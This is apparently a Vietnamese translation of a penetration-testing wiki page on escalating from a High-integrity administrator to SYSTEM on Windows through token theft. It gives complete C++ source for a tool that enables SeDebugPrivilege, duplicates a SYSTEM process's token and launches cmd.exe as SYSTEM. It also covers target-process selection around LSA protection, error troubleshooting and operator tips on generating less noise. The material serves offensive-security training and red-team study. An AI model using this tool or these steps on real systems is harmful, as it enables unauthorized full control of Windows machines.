# <span class="translation-source-anchor" id="seimpersonate-from-high-to-system"></span>SeImpersonate từ High lên System

{{#include ../../banners/hacktricks-training.md}}

Trang này nói về phiên bản **thủ công** để chuyển từ **tiến trình quản trị viên có Mức toàn vẹn cao** sang **`NT AUTHORITY\SYSTEM`** bằng cách **mở một tiến trình SYSTEM không được bảo vệ, sao chép token của tiến trình đó rồi khởi chạy tiến trình con bằng token ấy**.

Nếu bạn chỉ có **`SeImpersonatePrivilege`** / **`SeAssignPrimaryTokenPrivilege`** nhưng **không thể mở một tiến trình SYSTEM phù hợp**, cách dùng **Potato / named pipe** thường đáng tin cậy hơn:

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

Nếu mục tiêu của bạn không chỉ là `SYSTEM` mà còn là **token SYSTEM có nhiều đặc quyền nhất có thể**, hãy xem thêm:

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Phân loại nhanh

Trước khi thử đánh cắp token, hãy nhanh chóng xác thực ngữ cảnh:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege SeAssignPrimaryTokenPrivilege"
```

Ghi chú thực tế:

- Token quản trị viên **có Mức toàn vẹn cao** thường đủ để **bật `SeDebugPrivilege`** và mở nhiều tiến trình SYSTEM không được bảo vệ.
- **`CreateProcessWithTokenW` yêu cầu bên gọi có `SeImpersonatePrivilege`** . Nếu API này không thành công với lỗi `1314`, hãy chuyển sang `CreateProcessAsUserW` sau khi đã sao chép token chính của SYSTEM.
- Trên Windows hiện đại, **`lsass.exe` thường là mục tiêu không phù hợp** vì **bảo vệ LSA / PPL** chặn truy cập ngay cả với quản trị viên có `SeDebugPrivilege`. Ưu tiên **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** hoặc một tiến trình **`svchost.exe`** khởi chạy sớm chạy dưới quyền SYSTEM.
- Không phải tiến trình SYSTEM nào cũng có token hữu dụng như nhau. Nếu bạn có SYSTEM nhưng nhận thấy thiếu đặc quyền, hãy thử một tiến trình SYSTEM khác thay vì cho rằng kỹ thuật này không hoạt động.

## <span class="translation-source-anchor" id="pick-the-pid-carefully"></span>Chọn PID cẩn thận

Cách dễ nhất để thực hiện việc này một cách đáng tin cậy là **chọn một tiến trình SYSTEM có DACL thực sự cho phép Administrators truy vấn tiến trình và sao chép token của nó**.

Các lựa chọn tốt để thử trước:

- `winlogon.exe`
- `wininit.exe`
- `services.exe`
- một số tiến trình `svchost.exe` khởi chạy sớm chạy dưới quyền SYSTEM

Theo mặc định, hãy tránh:

- `lsass.exe` trên các máy chủ đã bật **RunAsPPL / bảo vệ LSA**
- các tiến trình được bảo vệ / nhạy cảm về bảo mật trả về `Access denied` ngay cả sau khi bật `SeDebugPrivilege`

Bạn có thể kiểm tra các tiến trình ứng viên cùng token/ACL của chúng bằng **Process Explorer** hoặc **Process Hacker** chạy với quyền nâng cao.

### <span class="translation-source-anchor" id="code"></span>Mã

Đoạn mã sau đây được lấy từ [bài viết này về access token](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962). Đoạn mã nhận **ID tiến trình làm đối số** và khởi chạy trình bao lệnh **với tư cách người dùng** của tiến trình đó.<sup>[[3]](#references)</sup>\
Khi chạy trong một tiến trình có Mức toàn vẹn cao, bạn có thể **chỉ định PID của một tiến trình chạy dưới quyền System** (chẳng hạn như `winlogon`, `wininit`) rồi thực thi `cmd.exe` với quyền SYSTEM.<sup>[[3]](#references)</sup>

```cpp
impersonateuser.exe 1234
```

```cpp:impersonateuser.cpp
// From https://securitytimes.medium.com/understanding-and-abusing-access-tokens-part-ii-b9069f432962

#include <windows.h>
#include <iostream>
#include <Lmcons.h>
BOOL SetPrivilege(
	HANDLE hToken,          // access token handle
	LPCTSTR lpszPrivilege,  // name of privilege to enable/disable
	BOOL bEnablePrivilege   // to enable or disable privilege
)
{
	TOKEN_PRIVILEGES tp;
	LUID luid;
	if (!LookupPrivilegeValue(
		NULL,            // lookup privilege on local system
		lpszPrivilege,   // privilege to lookup
		&luid))        // receives LUID of privilege
	{
		printf("[-] LookupPrivilegeValue error: %u\n", GetLastError());
		return FALSE;
	}
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	if (bEnablePrivilege)
		tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	else
		tp.Privileges[0].Attributes = 0;
	// Enable the privilege or disable all privileges.
	if (!AdjustTokenPrivileges(
		hToken,
		FALSE,
		&tp,
		sizeof(TOKEN_PRIVILEGES),
		(PTOKEN_PRIVILEGES)NULL,
		(PDWORD)NULL))
	{
		printf("[-] AdjustTokenPrivileges error: %u\n", GetLastError());
		return FALSE;
	}
	if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
	{
		printf("[-] The token does not have the specified privilege. \n");
		return FALSE;
	}
	return TRUE;
}
std::string get_username()
{
	TCHAR username[UNLEN + 1];
	DWORD username_len = UNLEN + 1;
	GetUserName(username, &username_len);
	std::wstring username_w(username);
	std::string username_s(username_w.begin(), username_w.end());
	return username_s;
}
int main(int argc, char** argv) {
	// Print whoami to compare to thread later
	printf("[+] Current user is: %s\n", (get_username()).c_str());
	// Grab PID from command line argument
	char* pid_c = argv[1];
	DWORD PID_TO_IMPERSONATE = atoi(pid_c);
	// Initialize variables and structures
	HANDLE tokenHandle = NULL;
	HANDLE duplicateTokenHandle = NULL;
	STARTUPINFO startupInfo;
	PROCESS_INFORMATION processInformation;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFO));
	ZeroMemory(&processInformation, sizeof(PROCESS_INFORMATION));
	startupInfo.cb = sizeof(STARTUPINFO);
	// Add SE debug privilege
	HANDLE currentTokenHandle = NULL;
	BOOL getCurrentToken = OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &currentTokenHandle);
	if (SetPrivilege(currentTokenHandle, L"SeDebugPrivilege", TRUE))
	{
		printf("[+] SeDebugPrivilege enabled!\n");
	}
	// Call OpenProcess(), print return code and error code
	HANDLE processHandle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, true, PID_TO_IMPERSONATE);
	if (GetLastError() == NULL)
		printf("[+] OpenProcess() success!\n");
	else
	{
		printf("[-] OpenProcess() Return Code: %i\n", processHandle);
		printf("[-] OpenProcess() Error: %i\n", GetLastError());
	}
	// Call OpenProcessToken(), print return code and error code
	BOOL getToken = OpenProcessToken(processHandle, MAXIMUM_ALLOWED, &tokenHandle);
	if (GetLastError() == NULL)
		printf("[+] OpenProcessToken() success!\n");
	else
	{
		printf("[-] OpenProcessToken() Return Code: %i\n", getToken);
		printf("[-] OpenProcessToken() Error: %i\n", GetLastError());
	}
	// Impersonate user in a thread
	BOOL impersonateUser = ImpersonateLoggedOnUser(tokenHandle);
	if (GetLastError() == NULL)
	{
		printf("[+] ImpersonatedLoggedOnUser() success!\n");
		printf("[+] Current user is: %s\n", (get_username()).c_str());
		printf("[+] Reverting thread to original user context\n");
		RevertToSelf();
	}
	else
	{
		printf("[-] ImpersonatedLoggedOnUser() Return Code: %i\n", getToken);
		printf("[-] ImpersonatedLoggedOnUser() Error: %i\n", GetLastError());
	}
	// Call DuplicateTokenEx(), print return code and error code
	BOOL duplicateToken = DuplicateTokenEx(tokenHandle, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &duplicateTokenHandle);
	if (GetLastError() == NULL)
		printf("[+] DuplicateTokenEx() success!\n");
	else
	{
		printf("[-] DuplicateTokenEx() Return Code: %i\n", duplicateToken);
		printf("[-] DupicateTokenEx() Error: %i\n", GetLastError());
	}
	// Call CreateProcessWithTokenW(), print return code and error code
	BOOL createProcess = CreateProcessWithTokenW(duplicateTokenHandle, LOGON_WITH_PROFILE, L"C:\\Windows\\System32\\cmd.exe", NULL, 0, NULL, NULL, &startupInfo, &processInformation);
	if (GetLastError() == NULL)
		printf("[+] Process spawned!\n");
	else
	{
		printf("[-] CreateProcessWithTokenW Return Code: %i\n", createProcess);
		printf("[-] CreateProcessWithTokenW Error: %i\n", GetLastError());
	}
	return 0;
}
```

## <span class="translation-source-anchor" id="useful-api--access-right-notes"></span>Ghi chú hữu ích về API / quyền truy cập

Mẫu dùng `MAXIMUM_ALLOWED`, nhưng khi thực hiện các thao tác thực tế, bạn nên ghi nhớ các quyền tối thiểu cần có:

- `OpenProcessToken()` chỉ yêu cầu **tay cầm tiến trình** được mở với quyền **`PROCESS_QUERY_LIMITED_INFORMATION`**.
- Để dùng `CreateProcessWithTokenW()`, **tay cầm token chính** phải có các quyền **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.<sup>[[1]](#references)</sup>
- `DuplicateTokenEx()` phải tạo một **token chính** (`TokenPrimary`), không chỉ là token mạo danh.
- Nếu bạn đã mạo danh SYSTEM nhưng `CreateProcessWithTokenW()` vẫn không chạy được và báo lỗi `1314`, hãy thử dùng `CreateProcessAsUserW()`.

Điều đó có nghĩa là **thường không cần mở tiến trình mục tiêu với quyền `PROCESS_ALL_ACCESS`, và việc này còn gây thêm nhiều tiếng ồn** so với chỉ yêu cầu các quyền cần thiết để truy vấn token.

## <span class="translation-source-anchor" id="error"></span>Lỗi

Đôi khi bạn có thể thử mạo danh System nhưng không thành công và thấy kết quả như sau:

```cpp
[+] OpenProcess() success!
[+] OpenProcessToken() success!
[-] ImpersonatedLoggedOnUser() Return Code: 1
[-] ImpersonatedLoggedOnUser() Error: 5
[-] DuplicateTokenEx() Return Code: 0
[-] DupicateTokenEx() Error: 5
[-] CreateProcessWithTokenW Return Code: 0
[-] CreateProcessWithTokenW Error: 1326
```

Điều này có nghĩa là ngay cả khi đang chạy ở mức Toàn vẹn cao, **bạn cũng không có đủ quyền** đối với tiến trình/token mục tiêu đó.\
Hãy kiểm tra quyền hiện tại của Quản trị viên đối với các tiến trình `svchost.exe` bằng **Process Explorer** (hoặc bạn cũng có thể dùng **Process Hacker**):

1. Chọn một tiến trình `svchost.exe`
2. Nhấp chuột phải --> Properties
3. Trong thẻ "Security", nhấp vào nút "Permissions" ở góc dưới bên phải
4. Nhấp vào "Advanced"
5. Chọn "Administrators" rồi nhấp vào "Edit"
6. Nhấp vào "Show advanced permissions"

![Mã - Lỗi: 6. Nhấp vào "Show advanced permissions"](<../../images/image (437).png>)

Hình trước hiển thị tất cả quyền mà "Administrators" có đối với tiến trình đã chọn (như bạn thấy, trong trường hợp `svchost.exe`, họ chỉ có quyền "Query")

Xem các quyền mà "Administrators" có đối với `winlogon.exe`:

![Mã - Lỗi: Xem các quyền mà "Administrators" có đối với winlogon.exe](<../../images/image (1102).png>)

Trong tiến trình đó, "Administrators" có thể "Read Memory" và "Read Permissions", điều này có lẽ cho phép họ mạo danh token được tiến trình này sử dụng.

### <span class="translation-source-anchor" id="common-failure-causes"></span>Các nguyên nhân lỗi thường gặp

- **`OpenProcess()` / `OpenProcessToken()` -> `5 (Access denied)`**: DACL của tiến trình chặn bạn hoặc mục tiêu là tiến trình **được bảo vệ/PPL**. Hãy chọn một tiến trình SYSTEM khác.
- **`DuplicateTokenEx()` -> `5 (Access denied)`**: tay cầm token của bạn được mở mà không có đủ quyền, hoặc DACL của token mục tiêu ngăn việc sao chép.
- **`CreateProcessWithTokenW()` -> `1314`**: hiện tại bên gọi chưa bật **`SeImpersonatePrivilege`** . Hãy thử bật quyền này trước hoặc dùng `CreateProcessAsUserW()` với token chính đã được nhân bản.
- **`CreateProcessWithTokenW()` -> `1326`** sau các lần thử trước đó: điều này thường chỉ có nghĩa là bước nhân bản token/giả mạo danh tính trước đó đã thất bại, nên không có token chính khả dụng để khởi chạy tiến trình con.

## <span class="translation-source-anchor" id="operator-notes"></span>Lưu ý dành cho người vận hành

- Kỹ thuật này rất hữu ích khi bạn đã có **quyền quản trị viên cục bộ + mức toàn vẹn cao** và chỉ muốn nhanh chóng, thủ công nâng lên SYSTEM mà không cần chạy dịch vụ hay chuỗi cưỡng ép qua named pipe.
- Trong các môi trường Windows 11 / Server được tăng cường bảo mật, **tính năng bảo vệ LSA ngày càng phổ biến**, nên quy trình giả định rằng luôn có thể đọc `lsass.exe` sẽ thiếu tin cậy. **`winlogon.exe` / `wininit.exe` / `services.exe` thường là những lựa chọn đầu tiên tốt hơn**.<sup>[[2]](#references)</sup>
- Nếu bạn có được ngữ cảnh **tài khoản dịch vụ** thay vì một màn hình quản trị viên đã nâng quyền, **họ Potato** thường phù hợp hơn trang này.



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Microsoft: CreateProcessWithTokenW](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [SensePost: Lạm dụng token Windows để xâm phạm Active Directory mà không chạm đến LSASS](https://sensepost.com/blog/2022/abusing-windows-tokens-to-compromise-active-directory-without-touching-lsass/)
- [3] [Tìm hiểu và lạm dụng token tiến trình — Phần II](https://medium.com/@seemant.bisht24/understanding-and-abusing-access-tokens-part-ii-b9069f432962)

{{#include ../../banners/hacktricks-training.md}}
